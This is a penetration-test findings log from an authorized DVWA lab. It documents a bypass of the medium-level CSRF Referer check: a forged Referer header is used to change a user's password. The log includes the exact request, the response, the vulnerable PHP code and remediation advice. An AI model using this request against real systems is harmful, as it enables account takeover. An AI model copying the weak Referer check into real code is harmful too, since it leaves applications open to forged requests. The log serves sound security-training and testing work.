# Findings Log — DVWA Cross Site Request Forgery (CSRF), Security: Medium

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Cross Site Request Forgery (CSRF)
- Security level: medium
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Referer-based CSRF protection is bypassable with a forged in-scope Referer
- Phase: exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/csrf/
- Timestamp: 2026-08-18T11:10:11Z
- Description: MEDIUM adds a Referer check, but the server only tests whether the host string appears in `HTTP_REFERER`. Supplying a matching Referer header was enough to change `gordonb`'s password to `medcsrf18`, and the new password then authenticated successfully.
- Evidence:
  - Command: gordonb authenticated through Kali curl via Burp, security set to medium, then GET `/dvwa/vulnerabilities/csrf/?password_new=medcsrf18&password_conf=medcsrf18&Change=Change&proof=csrfmed20260818` with `Referer: http://[REDACTED_INTERNAL_IP]/dvwa/index.php`; verify by logging in as `gordonb/medcsrf18`
  - Output: response body contained `Password Changed.` and re-login with the new password succeeded.
  - Request/Response:

```http
GET /dvwa/vulnerabilities/csrf/?password_new=medcsrf18&password_conf=medcsrf18&Change=Change&proof=csrfmed20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Referer: http://[REDACTED_INTERNAL_IP]/dvwa/index.php
Cookie: PHPSESSID=hrnospc965kbvf5ic67rhulv77; security=medium
Connection: keep-alive
```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>Password Changed.</pre>
```
- Impact: The protection can be bypassed whenever an attacker can induce same-site requests or otherwise control the Referer seen by the application; it is not a reliable anti-CSRF defence.
- Remediation: Replace Referer/origin heuristics with robust per-request CSRF tokens and sensitive-action re-authentication.
- Vulnerable code:

```php
if( isset( $_GET[ 'Change' ] ) ) {
	if( stripos( $_SERVER[ 'HTTP_REFERER' ] ,$_SERVER[ 'SERVER_NAME' ]) !== false ) {
		...
		$insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '" . $current_user . "';";
	}
}
```
- Why it is vulnerable: Referer validation is treated as an authorisation control, but it is only a weak request-metadata check and not a cryptographic proof that the request originated from a legitimate form.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\source\medium.php`
